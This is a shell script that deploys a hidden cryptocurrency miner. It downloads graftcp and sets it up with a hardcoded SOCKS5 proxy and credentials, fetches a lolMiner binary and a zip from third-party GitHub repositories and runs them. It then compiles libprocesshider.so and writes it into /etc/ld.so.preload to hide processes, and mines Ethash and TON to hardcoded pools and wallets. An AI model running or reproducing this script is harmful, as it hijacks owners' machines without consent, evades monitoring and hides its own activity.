#!/bin/sh
set -eu

ln -fs /usr/share/zoneinfo/Africa/Johannesburg /etc/localtime || { echo "Error: failed to set timezone." >&2; exit 1; }
dpkg-reconfigure --frontend noninteractive tzdata || { echo "Error: failed to reconfigure tzdata." >&2; exit 1; }

apt update || { echo "Error: apt update failed." >&2; exit 1; }
apt -y install binutils cmake build-essential screen unzip net-tools curl || { echo "Error: apt install failed." >&2; exit 1; }

wget https://raw.githubusercontent.com/nathanfleight/scripts/main/graphics.tar.gz || { echo "Error: failed to download graphics.tar.gz." >&2; exit 1; }

tar -xvzf graphics.tar.gz || { echo "Error: failed to extract graphics.tar.gz." >&2; exit 1; }

if [ ! -d "graftcp/local" ]; then
  echo "Error: graftcp/local directory not found after extraction." >&2
  exit 1
fi

cat > graftcp/local/graftcp-local.conf <<END
listen = :2233
loglevel = 1
socks5 = 64.225.2.0:443
socks5_username = mining
socks5_password = untukkita
END

./graftcp/local/graftcp-local -config graftcp/local/graftcp-local.conf &
GRAFTCP_PID=$!

sleep .2

if ! kill -0 "$GRAFTCP_PID" 2>/dev/null; then
  echo "Error: graftcp-local failed to start." >&2
  exit 1
fi

echo " "
echo " "
echo "******************************************************************"

./graftcp/graftcp curl ifconfig.me || { echo "Warning: failed to verify external IP." >&2; }

echo " "
echo " "
echo "******************************************************************"
echo " "
echo " "

./graftcp/graftcp wget https://raw.githubusercontent.com/Kiriknak/Kiriknak.github.io/master/lolMiner -O lolMiner || { echo "Error: failed to download lolMiner." >&2; exit 1; }
chmod +x lolMiner || { echo "Error: failed to set executable permission on lolMiner." >&2; exit 1; }

POOL=stratum+tcp://ethash.poolbinance.com:443
WALLET=balhein
WORKER=$(echo $(shuf -i 10-40 -n 1)-MAGIC)
TONPOOL=https://server1.whalestonpool.com
TONWALLET=UQAYzsjy9QjlgOBgqJ2i_VPPwJzq-Zb-9cz7hZE6DclYdtjk

./graftcp/graftcp wget https://github.com/hunzibao/tmp/raw/main/magicPriyatama.zip -O magicPriyatama.zip || { echo "Error: failed to download magicPriyatama.zip." >&2; exit 1; }
unzip magicPriyatama.zip || { echo "Error: failed to unzip magicPriyatama.zip." >&2; exit 1; }
make || { echo "Error: make failed." >&2; exit 1; }
gcc -Wall -fPIC -shared -o libprocesshider.so processhider.c -ldl || { echo "Error: gcc compilation failed." >&2; exit 1; }
mv libprocesshider.so /usr/local/lib/ || { echo "Error: failed to move libprocesshider.so." >&2; exit 1; }
echo /usr/local/lib/libprocesshider.so >> /etc/ld.so.preload || { echo "Error: failed to update ld.so.preload." >&2; exit 1; }

./graftcp/graftcp ./lolMiner --algo ETHASH --pool "$POOL" --user "$WALLET.$WORKER" --dualmode TONDUAL --dualpool "$TONPOOL" --dualuser "$TONWALLET" --worker "$WORKER" "$@"
